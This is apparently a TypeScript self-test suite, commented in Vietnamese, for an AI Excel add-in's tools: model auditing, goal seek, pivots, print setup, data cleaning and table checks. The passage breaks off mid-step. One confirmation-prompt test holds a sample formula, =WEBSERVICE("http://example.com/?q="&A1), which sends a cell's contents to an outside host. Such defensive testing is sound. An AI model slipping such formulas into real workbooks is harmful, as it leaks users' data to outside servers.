/* global Excel */
/** Tự kiểm tra Excel, phần Đợt 4: sửa biểu đồ và Pivot có sẵn, chuẩn bị in, tên vùng, kiểm toán mô hình, giải ngược, bảng nhạy cảm,
 *  hàm nguy hiểm, làm sạch dữ liệu, nhóm, bảo vệ, nhật ký và tô sáng. Chỉ đụng các sheet thử AIDN_KT_*; nhật ký thử ghi vào sheet
 *  riêng (không đụng "Nhật ký AI" thật) và không phụ thuộc cài đặt của người dùng. */
import { HostToolSet, UndoEntry } from "../core/agent/types";
import { HIGHLIGHT_COLOR } from "../core/auditlog";
import { withAuditTrail } from "./excelTrail";

interface Kit {
  /** Bộ công cụ Excel gốc (chưa bọc nhật ký) */
  base: HostToolSet;
  step: (name: string, fn: () => Promise<string | void>) => Promise<void>;
  expect: (cond: any, msg: string) => void;
  riskOf: (name: string, args: any) => Promise<string | null>;
}

export async function runExcelModelSelfTest({ base, step, expect, riskOf }: Kit): Promise<void> {
  const sfx = Date.now().toString(36).slice(-4);
  const M = "AIDN_KT_M_" + sfx;
  const NK = "AIDN_KT_NK_" + sfx;
  const NAME = "AIDN_KT_gia_dinh_" + sfx;
  const log: UndoEntry[] = [];
  const plain = withAuditTrail(base, { settings: () => ({}), describe: (c) => c.name });
  const run = (name: string, args: any = {}) => plain.execute(name, args, { log });
  let pivotSheet = "";
  let pivotName = "";

  const read = (address: string, what = "values") =>
    Excel.run(async (ctx) => {
      const r = ctx.workbook.worksheets.getItem(M).getRange(address);
      r.load(what);
      await ctx.sync();
      return (r as any)[what] as any[][];
    });

  await step("Đợt 4 · Dựng mô hình thử", async () => {
    await run("excel_add_sheet", { name: M });
    await run("excel_write_range", {
      sheet: M,
      address: "A1",
      values: [
        ["Chỉ tiêu", "Năm 1", "Năm 2", "Năm 3", "Năm 4", "Năm 5"],
        ["Doanh thu", "500", "=B2*(1+$B$8)", "590", "=D2*(1+$B$8)", "=E2*(1+$B$8)"],
        ["Chi phí", "=B2*$B$9", "=C2*$B$9", "=D2*$B$9", "=E2*$B$9", "=F2*$B$9"],
        ["Lợi nhuận gộp", "=B2-B3", "=C2-C3", "=D2-D3", "=E2-E3", "=F2-F3"],
        ["Quản lý", "=B2*0.05", "=C2*0.05", "=D2*0.05", "31", "=F2*0.05"],
        ["Lợi nhuận", "=B4-B5", "=C4-C5", "=D4-D5", "=E4-E3", "=F4-F5"],
        ["Tổng lợi nhuận", "=SUM(B6:F6)", "", "", "", ""],
        ["Tăng giá", "0.08", "", "", "", ""],
        ["Tỷ lệ chi phí", "0.62", "", "", "", ""],
        ["Thuế", "=B6*0.2", "82", "=D6*0.2", "=E6*0.2", "=F6*0.2"],
      ],
    });
    const v = await read("B7");
    expect(typeof v[0][0] === "number", `B7 không ra số: ${v[0][0]}`);
    return `Sheet ${M}, tổng lợi nhuận ${Math.round(v[0][0] * 100) / 100}`;
  });

  await step("Đợt 4 · Kiểm toán mô hình: cài 3 số gõ cứng + 1 công thức lệch, tìm đủ 4", async () => {
    const r = await run("excel_audit_model", { sheet: M });
    const hard = r.findings.filter((f: any) => f.kind === "hardcoded").map((f: any) => f.cell.split("!").pop());
    const odd = r.findings.filter((f: any) => f.kind === "inconsistent").map((f: any) => f.cell.split("!").pop());
    expect(hard.sort().join(",") === "C10,D2,E5", `Số gõ cứng tìm được: ${hard.join(",")} (cần C10, D2, E5)`);
    expect(odd.join(",") === "E6", `Công thức lệch tìm được: ${odd.join(",")} (cần E6)`);
    // Kiểm toán nhóm 2, 6/12/2026: mã sổ mã chung (XM) phải tới được kết quả công cụ (bản cũ rơi mất ở lớp Office)
    const noCodeM = (r.findings || []).filter((f: any) => !/^XM\d\d$/.test(String(f.code)));
    expect(r.findings.length && !noCodeM.length, `Phát hiện thiếu mã XM: ${JSON.stringify(noCodeM).slice(0, 300)}`);
    // Bản sạch: sửa 4 chỗ rồi kiểm lại, không còn báo
    await run("excel_write_range", { sheet: M, address: "D2", values: [["=C2*(1+$B$8)"]] });
    await run("excel_write_range", { sheet: M, address: "E5", values: [["=E2*0.05"]] });
    await run("excel_write_range", { sheet: M, address: "E6", values: [["=E4-E5"]] });
    await run("excel_write_range", { sheet: M, address: "C10", values: [["=C6*0.2"]] });
    const clean = await run("excel_audit_model", { sheet: M });
    expect(clean.counts.hardcoded === 0 && clean.counts.inconsistent === 0, `Bản đã sửa vẫn báo: ${clean.brief}`);
    expect(clean.counts.embedded_rate >= 2, "Chưa báo tỷ lệ gõ trong công thức (0.05, 0.2)");
    return `Bản cài lỗi: ${r.brief}. Bản đã sửa: 0 số gõ cứng, 0 công thức lệch`;
  });

  await step("Đợt 4 · Tên vùng: đặt, dùng trong công thức, liệt kê, xóa", async () => {
    const r = await run("excel_named_range", { action: "add", name: NAME, address: `${M}!B8` });
    await run("excel_write_range", { sheet: M, address: "H1", values: [[`=${r.name}*100`]] });
    const v = await read("H1");
    expect(Math.abs(v[0][0] - 8) < 1e-9, `H1 = ${v[0][0]}, cần 8`);
    const ls = await run("excel_list_objects", { sheet: M });
    expect(ls.names.some((n: any) => n.name === r.name), "Liệt kê không thấy tên vùng vừa đặt");
    const risk = await riskOf("excel_named_range", { action: "delete", name: r.name });
    expect(risk && /#NAME\?/.test(risk), `Xóa tên vùng không cảnh báo: ${risk}`);
    await run("excel_write_range", { sheet: M, address: "H1", values: [[""]] });
    await run("excel_named_range", { action: "delete", name: r.name });
    const ls2 = await run("excel_list_objects", { sheet: M });
    expect(!ls2.names.some((n: any) => n.name === r.name), "Tên vùng chưa bị xóa");
    return `${r.name} → ${r.address}; công thức =${r.name}*100 ra 8; đã xóa`;
  });

  await step("Đợt 4 · Giải ngược: đạt mục tiêu trong 0,1%, ô đầu vào về giá trị gốc", async () => {
    const before = await read("B7");
    const target = Math.round(before[0][0] * 1.2);
    const r = await run("excel_what_if", { mode: "goal_seek", input_cell: `${M}!B8`, target_cell: `${M}!B7`, target_value: target });
    expect(r.ok, `Không tìm được: ${r.error || r.message}`);
    const f = await read("B8", "formulas");
    const after = await read("B7");
    expect(f[0][0] === 0.08, `B8 sau khi giải ngược = ${f[0][0]}, cần giữ 0.08`);
    expect(after[0][0] === before[0][0], "B7 đã đổi sau khi giải ngược");
    // Kiểm bằng cách ghi thử đầu vào tìm được rồi trả lại
    await run("excel_write_range", { sheet: M, address: "B8", values: [[String(r.input_found)]] });
    const got = (await read("B7"))[0][0];
    await run("excel_write_range", { sheet: M, address: "B8", values: [["0.08"]] });
    const rel = Math.abs(got - target) / Math.abs(target);
    expect(rel <= 0.001, `Với B8 = ${r.input_found}, B7 = ${got}, lệch ${(rel * 100).toFixed(4)}% so với ${target}`);
    // Ô đầu vào là công thức thì từ chối
    let refused = "";
    try {
      await run("excel_what_if", { mode: "goal_seek", input_cell: `${M}!C2`, target_cell: `${M}!B7`, target_value: target });
    } catch (e: any) {
      refused = e.message;
    }
    expect(/công thức/.test(refused), "Ô đầu vào là công thức mà không bị từ chối");
    return `B8 = ${r.input_found} thì B7 = ${Math.round(got * 100) / 100} (mục tiêu ${target}, lệch ${(rel * 100).toFixed(4)}%, ${r.iterations} vòng); B8 vẫn 0,08`;
  });

  await step("Đợt 4 · Bảng nhạy cảm 2 biến, các ô về giá trị gốc", async () => {
    const r = await run("excel_what_if", { mode: "sensitivity", output_cell: `${M}!B7`, input_cell: `${M}!B8`, values: [0.05, 0.08, 0.1], input_cell_2: `${M}!B9`, values_2: [0.6, 0.62] });
    expect(r.table.length === 4 && r.table[0].length === 3, `Bảng sai kích thước: ${JSON.stringify(r.table).slice(0, 200)}`);
    const base0 = (await read("B7"))[0][0];
    expect(Math.abs(r.table[2][2] - base0) < 1e-6, `Ô (0,08; 0,62) = ${r.table[2][2]}, cần bằng hiện tại ${base0}`);
    expect(r.table[3][1] > r.table[1][1] && r.table[1][1] > r.table[1][2], "Số trong bảng không tăng theo giá, giảm theo chi phí");
    const f = await read("B8:B9", "formulas");
    expect(f[0][0] === 0.08 && f[1][0] === 0.62, `Ô đầu vào không về giá trị gốc: ${JSON.stringify(f)}`);
    return `3 × 2 phương án; B8, B9 vẫn 0,08 và 0,62`;
  });

  await step("Đợt 4 · Hỏi trước khi ghi công thức có hàm nguy hiểm", async () => {
    const a = await riskOf("excel_write_range", { sheet: M, address: "J1", values: [['=WEBSERVICE("http://example.com/?q="&A1)']] });
    expect(a && /WEBSERVICE/.test(a), `WEBSERVICE không được hỏi: ${a}`);
    const b = await riskOf("excel_write_range", { sheet: M, address: "J2", values: [['=INDIRECT("B"&2)']] });
    expect(b && /INDIRECT/.test(b), `INDIRECT không được hỏi: ${b}`);
    const c = await riskOf("excel_write_range", { sheet: M, address: "J3", values: [["=SUM(B2:B3)", 'Ghi chú: hàm INDIRECT( không dùng']] });
    expect(!c, `Hỏi nhầm với công thức thường: ${c}`);
    return "WEBSERVICE và INDIRECT: có hỏi; SUM và chữ thường: không hỏi";
  });

  await step("Đợt 4 · Sửa biểu đồ có sẵn: đổi kiểu và tiêu đề", async () => {
    const c = await run("excel_create_chart", { sheet: M, source_address: "A1:F3", chart_type: "column", title: "Cũ" });
    const r = await run("excel_edit_chart", { sheet: M, chart: c.chart, chart_type: "line", title: "Doanh thu và chi phí", y_axis_title: "Tỷ đồng", legend: "bottom" });
    const ls = await run("excel_list_objects", { sheet: M });
    const ch = ls.sheets[0].charts.find((x: any) => x.name === c.chart);
    expect(ch && /Line/.test(ch.type) && ch.title === "Doanh thu và chi phí", `Đọc lại biểu đồ: ${JSON.stringify(ch)}`);
    await log[log.length - 1].undo();
    log.pop();
    const ls2 = await run("excel_list_objects", { sheet: M });
    const ch2 = ls2.sheets[0].charts.find((x: any) => x.name === c.chart);
    expect(/Column/.test(ch2.type) && ch2.title === "Cũ", `Hoàn tác chưa trả lại biểu đồ: ${JSON.stringify(ch2)}`);
    return `${r.message}; Hoàn tác trả về cột, tiêu đề “Cũ”`;
  });

  await step("Đợt 4 · Biểu đồ từ cột nhãn và khối số nằm rời", async () => {
    const c = await run("excel_create_chart", { sheet: M, source_address: "A1:A6,E1:F6", chart_type: "bar", title: "Rời" });
    const n = await Excel.run(async (ctx) => {
      const s = ctx.workbook.worksheets.getItem(M).charts.getItem(c.chart).series;
      s.load("items/name");
      await ctx.sync();
      return s.items.map((x) => x.name).join(",");
    });
    expect(n === "Năm 4,Năm 5", `Chuỗi của biểu đồ: ${n}`);
    return `Hai chuỗi ${n}, nhãn lấy từ cột A`;
  });

  await step("Đợt 4 · Định dạng nhiều vùng rời trong một lệnh", async () => {
    await run("excel_format_range", { sheet: M, address: "B2:F2,B6:F6", bold: true });
    const b = await Excel.run(async (ctx) => {
      const ws = ctx.workbook.worksheets.getItem(M);
      const x = ws.getRange("B6").format.font;
      const y = ws.getRange("B4").format.font;
      x.load("bold");
      y.load("bold");
      await ctx.sync();
      return [x.bold, y.bold];
    });
    expect(b[0] === true && b[1] === false, `Đậm ở B6 / B4: ${b.join(" / ")}`);
    return "B2:F2 và B6:F6 đậm, hàng giữa không đổi";
  });

  await step("Đợt 4 · Thêm trường vào PivotTable có sẵn, lọc, làm mới", async () => {
    await run("excel_write_range", {
      sheet: M,
      address: "L1",
      values: [["Nhóm", "Quý", "Giá trị"], ["A", "Q1", "100"], ["B", "Q1", "200"], ["A", "Q2", "150"], ["B", "Q2", "250"]],
    });
    const p = await run("excel_create_pivot", { sheet: M, source_address: "L1:N5", rows: ["Nhóm"], values: [{ field: "Giá trị", summarize: "sum" }] });
    pivotSheet = p.sheet;
    pivotName = p.pivot;
    const r = await run("excel_edit_pivot", { pivot: pivotName, add_columns: ["Quý"], add_values: [{ field: "Giá trị", summarize: "average" }] });
    expect(r.columns.includes("Quý"), `Cột của Pivot: ${r.columns}`);
    expect(/Average/.test(r.values.join()), `Hàm tổng hợp: ${r.values}`);
    const fl = await run("excel_edit_pivot", { pivot: pivotName, filter: { field: "Nhóm", items: ["A"] } });
    const vals = await Excel.run(async (ctx) => {
      const rg = ctx.workbook.pivotTables.getItem(pivotName).layout.getRange();
      rg.load("values");
      await ctx.sync();
      return JSON.stringify(rg.values);
    });
    expect(/"A"/.test(vals) && !/"B"/.test(vals), `Sau lọc còn: ${vals.slice(0, 200)}`);
    await run("excel_edit_pivot", { pivot: pivotName, clear_filters: true, remove: ["Quý"], refresh: true });
    const ls = await run("excel_list_objects", { sheet: pivotSheet });
    const pv = ls.sheets[0].pivots[0];
    expect(pv && pv.columns.length === 0 && pv.rows.join() === "Nhóm", `Pivot sau khi bớt trường: ${JSON.stringify(pv)}`);
    return `${r.message}. ${fl.message}. Bớt lại còn hàng Nhóm`;
  });

  await step("Đợt 4 · Chuẩn bị in: vùng in, A4 ngang, vừa một trang ngang, dòng tiêu đề lặp", async () => {
    const r = await run("excel_page_setup", { sheet: M, print_area: "A1:F10", title_rows: "1:1", orientation: "landscape", paper: "A4", fit_width: 1, margins_cm: { top: 1.5, bottom: 1.5, left: 1, right: 1 }, footer: "Trang &P / &N" });
    const p = r.print;
    expect(p.print_area === "A1:F10", `Vùng in: ${p.print_area}`);
    expect(p.orientation === "landscape" && p.paper === "A4", `Hướng / khổ: ${p.orientation} / ${p.paper}`);
    expect(p.fit_width === 1 && !p.fit_height, `Co vừa: ${p.fit_width} × ${p.fit_height}`);
    expect(p.title_rows === "1:1", `Dòng tiêu đề lặp: ${p.title_rows}`);
    expect(Math.abs(p.margins_cm.left - 1) < 0.02 && p.footer === "Trang &P / &N", `Lề trái / chân trang: ${p.margins_cm.left} / ${p.footer}`);
    await log[log.length - 1].undo();
    log.pop();
    const ls = await run("excel_list_objects", { sheet: M });
    const q = ls.sheets[0].print;
    expect(q.orientation === "portrait" && !q.print_area && !q.title_rows && !q.fit_width, `Hoàn tác thiết lập in chưa sạch: ${JSON.stringify(q)}`);
    return `${r.message}; Hoàn tác trả về giấy dọc, không vùng in`;
  });

  await step("Soát bản in (3/12/2026): mở vùng in lên tiêu đề, thu cột, chữ trắng của Table, số làm tròn; Hoàn tác trả lại", async () => {
    const P = "AIDN_KT_IN_" + sfx;
    const colA = () =>
      Excel.run(async (ctx) => {
        const ws = ctx.workbook.worksheets.getItem(P);
        const c = ws.getRange("A:A");
        c.load("format/columnWidth");
        const n = ws.getRange("C5");
        n.load("numberFormat,text");
        await ctx.sync();
        return { w: c.format.columnWidth, fmt: n.numberFormat[0][0], text: n.text[0][0] };
      });
    await Excel.run(async (ctx) => {
      const ws = ctx.workbook.worksheets.add(P);
      ws.getRange("A1").values = [["DANH SÁCH HỘ GIA ĐÌNH ĐƯỢC BỒI THƯỜNG DỰ ÁN ĐƯỜNG GIAO THÔNG LIÊN XÃ TÂN LẬP - THƯỢNG CỬU"]];
      ws.getRange("A3:C6").values = [["STT", "Họ và tên", "Diện tích"], [1, "An", 120.5], [2, "Cường", 75.25], [3, "Hà", 210]];
      ws.getRange("C4:C6").numberFormat = [["#,##0.0"], ["#,##0.0"], ["#,##0.0"]];
      ws.tables.add(`'${P}'!A3:C6`, true).style = "TableStyleMedium2";
      await ctx.sync();
      ws.getRange("A3:C3").format.fill.color = "#DDEBF7";
      ws.getRange("A:A").format.columnWidth = 300;
      await ctx.sync();
    });
    // Tự giãn cột chỉ theo vùng A3:C6 (Office.js tự giãn theo cả cột, kể cả tiêu đề A1)
    const fit = await run("excel_format_range", { sheet: P, address: "A3:C6", autofit_columns: true });
    const w1 = (await colA()).w;
    expect(w1 < 60 && /thu về vừa chữ/.test(fit.message), `Tự giãn A3:C6 mà cột A còn ${w1}pt: ${fit.message}`);
    await log[log.length - 1].undo();
    log.pop();
    expect((await colA()).w > 250, "Hoàn tác tự giãn chưa trả cột A về 300pt");
    const r = await run("excel_page_setup", { sheet: P, print_area: "A3:C6", paper: "A4" });
    const after = await colA();
    expect(r.message.includes("Soát bản in:"), `Không có câu soát bản in: ${r.message}`);
    expect(r.print.print_area === "A1:C6", `Vùng in chưa mở lên tiêu đề: ${r.print.print_area}`);
    expect(after.w < 60, `Cột A chưa thu: ${after.w}pt`);
    expect(/màu đen/.test(r.message), `Chưa đổi chữ trắng của tiêu đề Table: ${r.message}`);
    expect(after.fmt === "#,##0.00" && after.text.endsWith("25"), `Số 75,25 vẫn làm tròn: ${after.fmt} → ${after.text}`);
    await log[log.length - 1].undo();
    log.pop();
    const back = await colA();
    expect(back.w > 250 && back.fmt === "#,##0.0", `Hoàn tác soát bản in chưa sạch: ${JSON.stringify(back)}`);
    await Excel.run(async (ctx) => {
      ctx.workbook.worksheets.getItem(P).delete();
      await ctx.sync();
    });
    return r.message.slice(r.message.indexOf("Soát bản in"));
  });

  await step("Xóa hàng (3/12/2026): câu hỏi và kết quả nêu nội dung hàng sắp xóa; Hoàn tác trả lại", async () => {
    const D = "AIDN_KT_XH_" + sfx;
    await Excel.run(async (ctx) => {
      ctx.workbook.worksheets.add(D).getRange("A1:C3").values = [["STT", "Họ tên", "Số tiền"], [1, "Nguyễn Văn An", 150000000], [2, "Đặng Văn Hùng", 2500000000]];
      await ctx.sync();
    });
    const risk = await riskOf("excel_insert_delete", { sheet: D, action: "delete_rows", at: "3" });
    expect(risk && risk.includes("hàng 3: 2 | Đặng Văn Hùng"), `Câu hỏi xóa hàng không nêu nội dung: ${risk}`);
    const r = await run("excel_insert_delete", { sheet: D, action: "delete_rows", at: "3" });
    expect(/nội dung đã xóa — hàng 3: 2 \| Đặng Văn Hùng/.test(r.message), `Kết quả xóa hàng không nêu nội dung: ${r.message}`);
    await log[log.length - 1].undo();
    log.pop();
    const back = await Excel.run(async (ctx) => {
      const x = ctx.workbook.worksheets.getItem(D).getRange("B3");
      x.load("values");
      await ctx.sync();
      return x.values[0][0];
    });
    expect(back === "Đặng Văn Hùng", `Hoàn tác xóa hàng chưa trả lại: ${back}`);
    await Excel.run(async (ctx) => {
      ctx.workbook.worksheets.getItem(D).delete();
      await ctx.sync();
    });
    return risk || "";
  });

  await step("Dòng tổng lệch cột (3/12/2026): ghi tổng lệch một cột thì kết quả có note_total; ghi đúng cột thì không", async () => {
    const D = "AIDN_KT_TL_" + sfx;
    await Excel.run(async (ctx) => {
      ctx.workbook.worksheets.add(D).getRange("A1:B3").values = [["Mã", "Số tiền"], ["A", 100], ["B", 250]];
      await ctx.sync();
    });
    const sai = await run("excel_write_range", { sheet: D, address: "B4", values: [["Tổng", "=SUM(B2:B3)"]] });
    expect(/C4 =SUM\(B2:B3\) cộng cột B nhưng nằm ở cột C/.test(sai.note_total || ""), `Không báo tổng lệch cột: ${sai.note_total}`);
    const dung = await run("excel_write_range", { sheet: D, address: "A4", values: [["Tổng", "=SUM(B2:B3)"]] });
    expect(!dung.note_total, `Báo nhầm khi tổng đúng cột: ${dung.note_total}`);
    await Excel.run(async (ctx) => {
      ctx.workbook.worksheets.getItem(D).delete();
      await ctx.sync();
    });
    return sai.note_total;
  });

  await step("Đợt 4 · Làm sạch: xóa dòng trùng (có hỏi), thay hàng loạt, tự điền ngày", async () => {
    await run("excel_write_range", {
      sheet: M,
      address: "P1",
      values: [["Mã", "Tình trạng"], ["HS01", "Chờ"], ["HS02", "Chờ"], ["HS01", "Chờ"], ["HS03", "Xong"], ["HS02", "Chờ"]],
    });
    const risk = await riskOf("excel_clean_data", { action: "remove_duplicates", sheet: M, address: "P1:Q6", columns: ["P"] });
    expect(risk && /dòng trùng/.test(risk), `Xóa dòng trùng không hỏi: ${risk}`);
    const d = await run("excel_clean_data", { action: "remove_duplicates", sheet: M, address: "P1:Q6", columns: ["P"] });
    expect(d.removed === 2 && d.remaining === 3, `Xóa ${d.removed}, còn ${d.remaining}`);
    // Chạy thật 2/12/2026: phải báo dòng trống Excel để lại ở cuối vùng (P5:Q6)
    expect(/2 dòng trống ở cuối vùng \([^)]*P5:Q6\)/.test(d.message), `Không báo dòng trống còn lại: ${d.message}`);
    const rp = await run("excel_clean_data", { action: "replace_all", sheet: M, address: "P1:Q6", find: "Chờ", replace: "Đang xử lý" });
    expect(rp.replaced === 2, `Thay ${rp.replaced} chỗ, cần 2`);
    const v = await read("P1:Q4");
    expect(v[1][1] === "Đang xử lý" && v[3][0] === "HS03", `Sau làm sạch: ${JSON.stringify(v)}`);
    await run("excel_write_range", { sheet: M, address: "S1", values: [["1"], ["2"]] });
    const fs = await run("excel_clean_data", { action: "fill_series", sheet: M, address: "S1:S2", fill_to: "S1:S6" });
    const s = await read("S1:S6");
    expect(s.map((x) => x[0]).join(",") === "1,2,3,4,5,6", `Tự điền: ${s.map((x) => x[0]).join(",")}`);
    // Hoàn tác thay hàng loạt và xóa dòng trùng: bảng về 5 dòng dữ liệu ban đầu
    const entries = log.filter((u) => /Thay hàng loạt|Xóa dòng trùng/.test(u.label));
    for (const u of entries.reverse()) await u.undo();
    const back = await read("P1:Q6");
    expect(back[5][0] === "HS02" && back[1][1] === "Chờ", `Hoàn tác làm sạch chưa đúng: ${JSON.stringify(back)}`);
    return `${d.message}; ${rp.message}; ${fs.message}; Hoàn tác trả đủ 5 dòng`;
  });

  await step("2/12/2026 · Tiện ích chữ trong ô (excel_text_tools): chuẩn hóa, chuyển mã TCVN3, hoa mỗi từ, tách họ tên (ghi đè thì hỏi), đọc số, chữ thành ngày, chữ số thành số (giữ số 0 đầu); ô công thức giữ nguyên; hoàn tác", async () => {
    await run("excel_format_range", { sheet: M, address: "BA5:BA8", number_format: "@" });
    await run("excel_write_range", { sheet: M, address: "BA1", values: [["  nguyễn   văn  an "], ["Hîp ®ång"], ['="a  "&"b"'], ["1500000"], ["05/03/2026"], ["75,25"], ["001080012345"], ["1.050"]] });
    await run("excel_write_range", { sheet: M, address: "BB1", values: [["cũ"]] });
    // Mốc hoàn tác SAU khi dựng dữ liệu thử: chỉ lùi các lệnh của tiện ích
    const mark = log.length;
    const f0 =(await read("BA3", "formulas"))[0][0];
    const pv = await run("excel_text_tools", { action: "normalize", sheet: M, address: "BA1:BA3", preview: true });
    expect(pv.would_change === 1 && (await read("BA1"))[0][0] === "  nguyễn   văn  an ", `Xem trước phải báo 1 ô và không ghi: ${JSON.stringify(pv).slice(0, 200)}`);
    await run("excel_text_tools", { action: "normalize", sheet: M, address: "BA1:BA3" });
    expect((await read("BA1"))[0][0] === "nguyễn văn an", `Chuẩn hóa: “${(await read("BA1"))[0][0]}”`);
    expect((await read("BA3", "formulas"))[0][0] === f0, "Ô công thức bị đổi");
    // Ô gõ .VnTime: chuyển xong đặt phông Unicode của bảng (ô BA1 cùng vùng), không cứng Times New Roman (Chạy thật 2/12/2026: bảng in lẫn phông)
    await run("excel_format_range", { sheet: M, address: "BA2", font_name: ".VnTime" });
    const base = await Excel.run(async (ctx) => {
      const ft = ctx.workbook.worksheets.getItem(M).getRange("BA1").format.font;
      ft.load("name");
      await ctx.sync();
      return ft.name;
    });
    const cl = await run("excel_text_tools", { action: "convert_legacy", sheet: M, address: "BA1:BA2", encoding: "tcvn3" });
    const f2 = await Excel.run(async (ctx) => {
      const ft = ctx.workbook.worksheets.getItem(M).getRange("BA2").format.font;
      ft.load("name");
      await ctx.sync();
      return ft.name;
    });
    expect((await read("BA2"))[0][0] === "Hợp đồng" && f2 === base, `Chuyển mã TCVN3: “${(await read("BA2"))[0][0]}”, phông ${f2} (cần ${base}); ${cl.message}`);
    // Chạy thật 3/12/2026: model nêu encoding "tcvn3" cho cả vùng có chữ Unicode "Ghi chú" → thành "Ghi chỳ". Chữ Unicode phải giữ nguyên
    await run("excel_write_range", { sheet: M, address: "BA19", values: [["Ghi chú"]] });
    await run("excel_text_tools", { action: "convert_legacy", sheet: M, address: "BA19", encoding: "tcvn3" });
    expect((await read("BA19"))[0][0] === "Ghi chú", `Chuyển mã làm hỏng chữ Unicode: “${(await read("BA19"))[0][0]}”`);
    await run("excel_text_tools", { action: "change_case", case: "title", sheet: M, address: "BA1" });
    expect((await read("BA1"))[0][0] === "Nguyễn Văn An", `Hoa mỗi từ: “${(await read("BA1"))[0][0]}”`);
    const risk = await riskOf("excel_text_tools", { action: "split_name", sheet: M, address: "BA1" });
    expect(risk && /ghi đè/.test(risk), `Tách họ tên đè ô có dữ liệu mà không hỏi: ${risk}`);
    await run("excel_text_tools", { action: "split_name", sheet: M, address: "BA1" });
    const nm = (await read("BB1:BC1"))[0];
    expect(nm[0] === "Nguyễn Văn" && nm[1] === "An", `Tách họ tên: ${JSON.stringify(nm)}`);
    await run("excel_text_tools", { action: "number_to_words", sheet: M, address: "BA4" });
    const w = String((await read("BB4"))[0][0]);
    expect(/^một triệu năm trăm nghìn đồng$/i.test(w), `Đọc số: “${w}”`);
    // Ghi kết quả vào cột chọn (output) thay vì cột kế bên — Chạy thật 2/12/2026 đè mất cột Ghi chú
    const rk = await riskOf("excel_text_tools", { action: "number_to_words", sheet: M, address: "BA4", output: "BE4" });
    await run("excel_text_tools", { action: "number_to_words", sheet: M, address: "BA4", output: "BE4" });
    const we = String((await read("BE4"))[0][0]);
    expect(!rk && /^một triệu năm trăm nghìn đồng$/i.test(we), `Đọc số vào ô chọn BE4: “${we}”; hỏi: ${rk}`);
    await run("excel_text_tools", { action: "text_to_date", sheet: M, address: "BA5" });
    const dv = (await read("BA5"))[0][0];
    const dt = (await read("BA5", "text"))[0][0];
    expect(typeof dv === "number" && dt === "05/03/2026", `Chữ thành ngày: giá trị ${dv}, hiển thị ${dt}`);
    // Chữ số → số (Chạy thật 2/12/2026): kiểu Việt, giữ CCCD có số 0 đầu là chữ, định dạng đủ 2 chữ số thập phân (75,25 không in thành 75,3)
    const tn = await run("excel_text_tools", { action: "text_to_number", sheet: M, address: "BA6:BA8" });
    const nv = (await read("BA6:BA8")).map((x: any[]) => x[0]);
    const nf = String((await read("BA6", "numberFormat"))[0][0]);
    expect(nv[0] === 75.25 && nv[1] === "001080012345" && nv[2] === 1050 && /0\.00$/.test(nf) && /số 0 đầu/.test(tn.message), `Chữ số thành số: ${JSON.stringify(nv)}, định dạng ${nf}; ${tn.message}`);
    // Định dạng ít chữ số thập phân hơn số thật thì lệnh định dạng phải báo (model đặt "#,##0.0" làm 75,25 in thành 75,3)
    const fr = await run("excel_format_range", { sheet: M, address: "BA6", number_format: "#,##0.0" });
    expect(/làm tròn khi hiện và in 1 ô/.test(fr.message) && /#,##0\.00/.test(fr.message), `Định dạng làm tròn mà không báo: ${fr.message}`);
    const steps = log.length - mark;
    for (const u of log.slice(mark).reverse()) await u.undo();
    log.length = mark;
    const back = await read("BA1:BB1");
    expect(back[0][0] === "  nguyễn   văn  an " && back[0][1] === "cũ", `Hoàn tác chưa về như cũ: ${JSON.stringify(back)}`);
    expect((await read("BA2"))[0][0] === "Hîp ®ång" && (await read("BA5", "text"))[0][0] === "05/03/2026" && typeof (await read("BA5"))[0][0] === "string", "Hoàn tác chuyển mã / chữ thành ngày chưa về như cũ");
    expect((await read("BA6"))[0][0] === "75,25", `Hoàn tác chữ số thành số chưa về như cũ: ${(await read("BA6"))[0][0]}`);
    return `Chuẩn hóa, chuyển mã, hoa mỗi từ, tách họ tên (có hỏi ghi đè), đọc số “${w}”, chữ thành ngày, chữ số thành số (CCCD giữ nguyên); ô công thức nguyên; hoàn tác ${steps} bước về y cũ`;
  });

  await step("4/12/2026 · Soát bảng (excel_check_table): cài số dạng chữ, CCCD mất số 0, CCCD trùng, STT nhảy, tên viết khác — bắt đủ, không ghi gì; bảng sạch không báo", async () => {
    await run("excel_format_range", { sheet: M, address: "BE1:BI7", number_format: "@" });
    await run("excel_format_range", { sheet: M, address: "BH3", number_format: "General" });
    await run("excel_format_range", { sheet: M, address: "BI2:BI7", number_format: "#,##0" });
    await run("excel_write_range", {
      sheet: M,
      address: "BE1",
      values: [
        ["STT", "Họ và tên", "Số CCCD", "Ghi chú", "Số tiền"],
        ["1", "Nguyễn Văn Hòa", "001085012345", "", "150000000"],
        ["2", "Lê Văn An", "001086012346", "", "250000000"],
        ["4", "nguyễn văn hoà", "001085012345", "", "98500000"],
        ["5", "Trần Bình", "024190000123", "", "120000000"],
        ["6", "Đỗ Châu", "036088001234", "", "75000000"],
        ["7", "Phạm Dũng", "079201009999", "", "60000000"],
      ],
    });
    // Số dạng chữ: ghi đè một ô tiền thành chữ; CCCD mất số 0: một ô CCCD thành số
    await run("excel_format_range", { sheet: M, address: "BI4", number_format: "@" });
    await run("excel_write_range", { sheet: M, address: "BI4", values: [["98.500.000"]] });
    await run("excel_format_range", { sheet: M, address: "BG6", number_format: "General" });
    await run("excel_write_range", { sheet: M, address: "BG6", values: [["36088001234"]] });
    const before = await read("BE1:BI7", "formulas");
    const mark = log.length;
    const r = await run("excel_check_table", { sheet: M, address: "BE1:BI7" });
    const ks = (r.findings || []).map((f: any) => f.kind);
    for (const k of ["number_as_text", "lost_leading_zero", "duplicate_key", "stt", "name_variant"]) expect(ks.includes(k), `Soát bảng thiếu ${k}: ${JSON.stringify(r).slice(0, 600)}`);
    // Kiểm toán nhóm 2, 6/12/2026: mã sổ mã chung (XB) phải tới được kết quả công cụ (bản cũ rơi mất ở lớp Office)
    const noCodeB = (r.findings || []).filter((f: any) => !/^XB\d\d$/.test(String(f.code)));
    expect(!noCodeB.length, `Phát hiện thiếu mã XB: ${JSON.stringify(noCodeB).slice(0, 300)}`);
    expect((r.findings.find((f: any) => f.kind === "number_as_text") || {}).code === "XB01", "number_as_text phải mang mã XB01");
    expect(log.length === mark && JSON.stringify(await read("BE1:BI7", "formulas")) === JSON.stringify(before), "Soát bảng không được ghi gì vào sổ tính");
    const at = (k: string) => (r.findings.find((f: any) => f.kind === k) || {}).cell || "";
    expect(/BI4$/.test(at("number_as_text")) && /BG6$/.test(at("lost_leading_zero")) && /BG4$/.test(at("duplicate_key")) && /BE4$/.test(at("stt")), `Sai ô: ${JSON.stringify(r.findings.map((f: any) => [f.kind, f.cell]))}`);
